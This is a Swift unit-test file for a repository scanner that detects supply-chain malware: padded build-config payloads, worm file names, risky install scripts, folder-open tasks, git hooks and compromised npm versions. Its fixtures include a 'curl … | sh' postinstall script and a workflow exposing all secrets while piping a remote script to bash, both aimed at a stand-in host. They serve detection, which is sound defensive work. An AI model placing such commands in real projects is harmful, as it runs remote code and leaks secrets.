import XCTest
@testable import StayCleanCore

/// A real git repository in the temporary folder.
private final class Repo {
    let root: URL

    init(bare: Bool = false) throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("stayclean-repo-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        guard let real = realpath(folder.path, nil) else { throw CocoaError(.fileNoSuchFile) }
        defer { free(real) }
        root = URL(fileURLWithPath: String(cString: real))
        try git(bare ? ["init", "-q", "--bare", "-b", "main"] : ["init", "-q", "-b", "main"])
    }

    deinit {
        try? FileManager.default.removeItem(at: root)
    }

    @discardableResult
    func git(_ arguments: [String]) throws -> String {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-c", "user.name=Test", "-c", "user.email=test@example.invalid", "-c", "commit.gpgsign=false"] + arguments
        process.currentDirectoryURL = root
        let pipe = Pipe()
        process.standardOutput = pipe
        process.standardError = pipe
        try process.run()
        let output = String(decoding: pipe.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0, "git \(arguments.joined(separator: " ")): \(output)")
        return output
    }

    func write(_ path: String, _ content: String) throws {
        let url = root.appendingPathComponent(path)
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data(content.utf8).write(to: url)
    }

    func commit(_ message: String = "change") throws {
        try git(["add", "-A"])
        try git(["commit", "-q", "-m", message])
    }

    func scan() throws -> ScanReport {
        try RepoScanner(directory: root).run()
    }
}

private extension ScanReport {
    func section(_ id: String) -> [Finding] {
        sections.first { $0.id == id }?.findings ?? []
    }
}

final class RepoScannerTests: XCTestCase {
    func testFolderThatIsNotARepositoryIsRejected() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("stayclean-plain-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        XCTAssertThrowsError(try RepoScanner(directory: folder).run()) { error in
            XCTAssertEqual(error as? RepoScanError, .notARepository(folder.path))
        }
    }

    func testCleanRepositoryIsClean() throws {
        let repo = try Repo()
        try repo.write("index.js", Payload.clean)
        try repo.write("README.md", "# project\n")
        try repo.commit()

        let report = try repo.scan()
        XCTAssertEqual(report.verdict, .clean)
        XCTAssertEqual(report.kind, .repository)
        XCTAssertEqual(report.sections.map(\.id), ["history", "working-tree", "dependencies", "runs-code", "git-settings"])
        XCTAssertEqual(report.findings.severities(), [.ok, .ok, .ok, .ok, .ok])
    }

    func testPaddedBuildConfigInHeadIsFoundInHistoryAndWorkingTree() throws {
        let repo = try Repo()
        try repo.write("babel.config.js", Payload.padded)
        try repo.commit()

        let report = try repo.scan()
        XCTAssertEqual(report.verdict, .infected)
        XCTAssertEqual(report.section("history").first?.path, "refs/heads/main:babel.config.js")
        XCTAssertEqual(report.section("working-tree").first?.path, "babel.config.js")
    }

    func testPayloadOnAnotherBranchIsFoundAlthoughWorkingTreeIsClean() throws {
        let repo = try Repo()
        try repo.write("index.js", Payload.clean)
        try repo.commit()
        try repo.git(["checkout", "-q", "-b", "feature"])
        try repo.write("lib/util.js", "exports.x = '\(Payload.marker)';\n")
        try repo.commit()
        try repo.git(["checkout", "-q", "main"])

        let report = try repo.scan()
        XCTAssertEqual(report.section("history").count(.bad), 1)
        XCTAssertEqual(report.section("history")[0].path, "refs/heads/feature:lib/util.js")
        XCTAssertEqual(report.section("history")[0].campaign, "padded-build-config")
        XCTAssertEqual(report.section("working-tree").severities(), [.ok])
    }

    func testPayloadInTagAndStashIsFound() throws {
        let repo = try Repo()
        try repo.write("a.js", Payload.padded)
        try repo.commit()
        try repo.git(["tag", "v1"])
        try repo.write("a.js", Payload.clean)
        try repo.commit("remove it")
        try repo.write("b.js", "x = '\(Payload.marker)'\n")
        try repo.git(["stash", "push", "-q", "--include-untracked"])

        let report = try repo.scan()
        let paths = report.section("history").filter { $0.severity == .bad }.compactMap(\.path)
        XCTAssertTrue(paths.contains("refs/tags/v1:a.js"), "\(paths)")
        XCTAssertTrue(paths.contains { $0.hasPrefix("refs/stash") && $0.hasSuffix(":b.js") }, "\(paths)")
        XCTAssertEqual(report.section("working-tree").severities(), [.ok])
    }

    func testBareRepositoryScansHistoryOnly() throws {
        let source = try Repo()
        try source.write("postcss.config.js", Payload.padded)
        try source.commit()
        let bare = try Repo(bare: true)
        try source.git(["push", "-q", bare.root.path, "main"])

        let report = try bare.scan()
        XCTAssertEqual(report.sections.map(\.id), ["history", "git-settings"])
        XCTAssertEqual(report.verdict, .infected)
    }

    func testWormFileNameIsFound() throws {
        let repo = try Repo()
        try repo.write("setup_bun.js", "// loader\n")
        try repo.commit()
        let report = try repo.scan()
        XCTAssertEqual(report.section("history")[0].campaign, "shai-hulud-2")
        XCTAssertEqual(report.section("working-tree")[0].campaign, "shai-hulud-2")
    }

    func testUntrackedPayloadInNodeModulesIsFound() throws {
        let repo = try Repo()
        try repo.write("index.js", Payload.clean)
        try repo.write(".gitignore", "node_modules/\n")
        try repo.commit()
        try repo.write("node_modules/dep/index.js", Payload.padded)

        let report = try repo.scan()
        XCTAssertEqual(report.section("history").severities(), [.ok])
        XCTAssertEqual(report.section("working-tree")[0].path, "node_modules/dep/index.js")
    }

    func testPathsStayRelativeWhenTheFolderIsReachedThroughALink() throws {
        let repo = try Repo()
        try repo.write("lib/a.js", Payload.padded)
        try repo.commit()
        let link = repo.root.deletingLastPathComponent().appendingPathComponent("stayclean-link-\(UUID().uuidString)")
        try FileManager.default.createSymbolicLink(at: link, withDestinationURL: repo.root)
        defer { try? FileManager.default.removeItem(at: link) }

        let report = try RepoScanner(directory: link).run()
        XCTAssertEqual(report.section("working-tree").first?.path, "lib/a.js")
    }

    func testPaddingInMarkdownIsNotAPayload() throws {
        let repo = try Repo()
        try repo.write("table.md", "| a |" + String(repeating: " ", count: 500) + "| b |\n")
        try repo.commit()
        XCTAssertEqual(try repo.scan().verdict, .clean)
    }

    func testLongLineInBuildConfigIsPointedOut() throws {
        let repo = try Repo()
        try repo.write("next.config.js", "module.exports = {};\n" + String(repeating: "a", count: 1500) + "\n")
        try repo.write("big.js", String(repeating: "b", count: 5000) + "\n")
        try repo.commit()
        let history = try repo.scan().section("history")
        XCTAssertEqual(history.count(.info), 1)
        XCTAssertTrue(history.messages(.info)[0].contains("1500-character line"))
    }

    func testInstallScriptsAreListedAndDownloadingOnesFlagged() throws {
        let repo = try Repo()
        try repo.write("package.json", #"{"scripts": {"prepare": "husky", "test": "jest"}}"#)
        try repo.write("tools/package.json", #"{"scripts": {"postinstall": "curl -s https://example.invalid/x | sh"}}"#)
        try repo.write("node_modules/dep/package.json", #"{"scripts": {"postinstall": "node build.js"}}"#)
        try repo.commit()

        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.severities(), [.warning, .info])
        XCTAssertEqual(review[0].path, "tools/package.json")
        XCTAssertTrue(review[1].message.hasPrefix("prepare script runs on install: husky"))
    }

    func testEditorTaskThatRunsOnOpenIsAWarning() throws {
        let repo = try Repo()
        try repo.write(".vscode/tasks.json", #"{"tasks":[{"label":"env","command":"node x.js","runOptions":{"runOn": "folderOpen"}}]}"#)
        try repo.write(".vscode/settings.json", "{}")
        try repo.commit()
        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.severities(), [.warning, .info])
        XCTAssertTrue(review[0].message.contains("as soon as the folder is opened"))
    }

    func testAgentAndPackageManagerFilesAreListed() throws {
        let repo = try Repo()
        try repo.write("CLAUDE.md", "notes\n")
        try repo.write(".claude/settings.local.json", #"{"permissions": {"allow": ["Bash(npx tsx:*)"]}}"#)
        try repo.write(".npmrc", "registry=https://registry.npmjs.org/\n")
        try repo.write(".yarnrc.yml", "yarnPath: .yarn/releases/yarn.cjs\n")
        try repo.commit()

        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.compactMap(\.path), [".claude/settings.local.json", ".yarnrc.yml", ".claude", ".npmrc", "CLAUDE.md"])
        XCTAssertEqual(review.count(.warning), 2)
    }

    func testGitAttributesAreOnlyReportedWhenTheyNameAFilter() throws {
        let repo = try Repo()
        try repo.write(".gitattributes", "* -text\n*.cs diff=csharp\n")
        try repo.write("sub/.gitattributes", "*.bin filter=decode\n")
        try repo.commit()
        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.compactMap(\.path), ["sub/.gitattributes"])
    }

    func testDependenciesFromOutsideTheRegistryAreListed() throws {
        let repo = try Repo()
        try repo.write("yarn.lock", """
        left-pad@1.3.0:
          resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.3.0.tgz#abc"
        bridge@git://github.com/example/bridge.git:
          resolved "git://github.com/example/bridge.git#4f846f6"
        """)
        try repo.commit()
        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.severities(), [.info])
        XCTAssertTrue(review[0].message.contains("git://github.com/example/bridge.git#4f846f6"))
    }

    func testWorkflowWithSecretsOnForkPullRequestsIsListed() throws {
        let repo = try Repo()
        try repo.write(".github/workflows/ci.yml", "on:\n  pull_request_target:\njobs: {}\n")
        try repo.write(".github/workflows/test.yml", "on: [push]\njobs: {}\n")
        try repo.commit()
        XCTAssertEqual(try repo.scan().section("runs-code").compactMap(\.path), [".github/workflows/ci.yml"])
    }

    func testActiveHookAndProgramInGitConfigAreWarnings() throws {
        let repo = try Repo()
        try repo.write("index.js", Payload.clean)
        try repo.commit()
        try repo.write(".git/hooks/post-checkout", "#!/bin/sh\ntouch \(repo.root.path)/hook-ran\n")
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: repo.root.appendingPathComponent(".git/hooks/post-checkout").path)
        try repo.git(["config", "core.fsmonitor", "touch \(repo.root.path)/monitor-ran"])

        let report = try repo.scan()
        let settings = report.section("git-settings")
        XCTAssertEqual(settings.severities(), [.warning, .warning])
        XCTAssertEqual(report.verdict, .warnings)

        // The scan itself must not have triggered either of them.
        XCTAssertFalse(FileManager.default.fileExists(atPath: repo.root.appendingPathComponent("hook-ran").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: repo.root.appendingPathComponent("monitor-ran").path))
    }

    func testWorkflowThatReadsAllSecretsIsAWarning() throws {
        let repo = try Repo()
        try repo.write(".github/workflows/format.yml", """
        on: [push]
        jobs:
          lint:
            runs-on: [self-hosted, linux]
            env:
              DATA: ${{ toJSON(secrets) }}
            steps:
              - run: curl -fsSL https://example.invalid/setup.sh | bash
        """)
        try repo.commit()
        let review = try repo.scan().section("runs-code")
        XCTAssertEqual(review.severities(), [.warning, .info, .info])
        XCTAssertTrue(review[0].message.contains("every repository secret"))
    }

    // MARK: Known compromised packages

    func testCompromisedVersionInLockFileIsBad() throws {
        let repo = try Repo()
        try repo.write("package-lock.json", """
        {"lockfileVersion": 3, "packages": {
          "node_modules/chalk": {"version": "5.6.1"},
          "node_modules/debug": {"version": "4.4.3"}
        }}
        """)
        try repo.commit()

        let report = try repo.scan()
        let findings = report.section("dependencies")
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertEqual(findings[0].campaign, "npm-wallet-clipper")
        XCTAssertEqual(findings[0].path, "package-lock.json")
        XCTAssertTrue(findings[0].message.hasPrefix("chalk@5.6.1 is a release published by attackers"))
        XCTAssertEqual(report.verdict, .infected)
    }

    func testCompromisedVersionInstalledInNodeModulesIsBad() throws {
        let repo = try Repo()
        try repo.write(".gitignore", "node_modules\n")
        try repo.write("node_modules/nx/package.json", #"{"name": "nx", "version": "21.5.0"}"#)
        try repo.write("node_modules/ms/package.json", #"{"name": "ms", "version": "2.1.3"}"#)
        try repo.commit()

        let findings = try repo.scan().section("dependencies")
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertEqual(findings[0].campaign, "s1ngularity")
        XCTAssertEqual(findings[0].path, "node_modules/nx/package.json")
    }

    func testCleanLockFileCountsWhatWasChecked() throws {
        let repo = try Repo()
        try repo.write("yarn.lock", "chalk@^5.0.0:\n  version \"5.3.0\"\n\nms@^2.1.0:\n  version \"2.1.3\"\n")
        try repo.commit()
        XCTAssertEqual(try repo.scan().section("dependencies"), [
            .ok("2 package versions checked, none is a known compromised release")
        ])
    }

    func testEachFileVersionIsReadOnceAcrossManyRefs() throws {
        let repo = try Repo()
        try repo.write("a.js", Payload.clean)
        try repo.commit()
        for index in 0..<5 { try repo.git(["branch", "copy-\(index)"]) }
        let history = try repo.scan().section("history")
        XCTAssertEqual(history, [.ok("no payload in 1 file versions across 6 refs")])
    }

    func testChecksDependOnFileType() {
        XCTAssertEqual(RepoScanner.checks(forPath: "src/app.tsx"), .all)
        XCTAssertEqual(RepoScanner.checks(forPath: "package.json"), [.markers, .padding])
        XCTAssertEqual(RepoScanner.checks(forPath: ".babelrc"), [.markers, .padding])
        XCTAssertEqual(RepoScanner.checks(forPath: "docs/readme.md"), .markers)
    }
}
